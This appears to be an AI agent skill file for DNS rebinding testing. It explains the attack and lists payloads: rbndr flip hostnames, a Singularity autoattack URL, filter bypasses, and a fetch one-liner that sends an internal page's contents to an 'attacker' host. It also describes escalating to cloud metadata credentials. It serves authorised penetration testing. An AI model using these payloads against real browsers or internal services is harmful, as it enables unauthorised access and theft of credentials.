---
name: dns-rebinding
description: "DNS rebinding testing. Use when a victim browser (or SSRF-capable server) fetches an attacker domain and you need to reach a no-auth internal/localhost service past same-origin or IP filters."
metadata:
  user-invocable: "true"
---

# DNS Rebinding

## Shortcut
Serve a domain whose DNS flips from a public IP (first load) to an internal/localhost IP (short TTL) after the page loads. Victim JS then talks to the internal service "same-origin" and reads responses. Easiest path: use Singularity or an rbndr hostname, host the autoattack page, and target a no-auth internal service (router UI, metadata, debug port).

## Detection
- Confirm the target makes requests to attacker-controlled hostnames (webhook/SSRF/preview bots, or a browser that loads your page).
- Confirm the internal service has no origin/auth check (CSRF-token-free JSON API, local admin panel).
- False positives: services requiring auth or non-simple CORS preflight won't be readable; DNS pinning in the client may block the flip (needs a real exploit to confirm).

## Payloads
rbndr hostname (hex-encodes both IPs, flips between them):
```
# 7f000001 = 127.0.0.1, c0a80001 = 192.168.0.1
7f000001.c0a80001.rbndr.us
```
Singularity quickstart:
```
# run Singularity server, then victim browses:
http://rebinder.<yourdomain>:8080/autoattack.html
```
Victim-side read after rebind (same-origin to internal):
```js
fetch('http://victim-domain/').then(r=>r.text()).then(d=>fetch('//attacker/?d='+btoa(d)))
```

## Bypasses
DNS protections that block RFC1918 in responses:
```
0.0.0.0                 # reaches localhost past 127.0.0.0/8 filters
CNAME -> target.local   # internal name, IP-filter never sees a private IP
CNAME -> localhost.     # bypass 127.0.0.1 filters
```
Multi-answer / IPv6-vs-IPv4 fallback tricks for faster, more reliable flips (Chrome/Safari).

## Escalation & Impact
- Read/action on internal-only services: router config change, cloud metadata (`169.254.169.254`) creds, Kubernetes/etcd, debug ports, internal admin.
- Demonstrate by reading one internal-only response (e.g. metadata token) from the victim/browser context.

## Tools
- [singularity](https://github.com/nccgroup/singularity) (+ rebind.it), [rbndr](https://github.com/taviso/rbndr) (+ rebinder helper).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/DNS%20Rebinding
- https://github.com/nccgroup/singularity/wiki/Protection-Bypasses
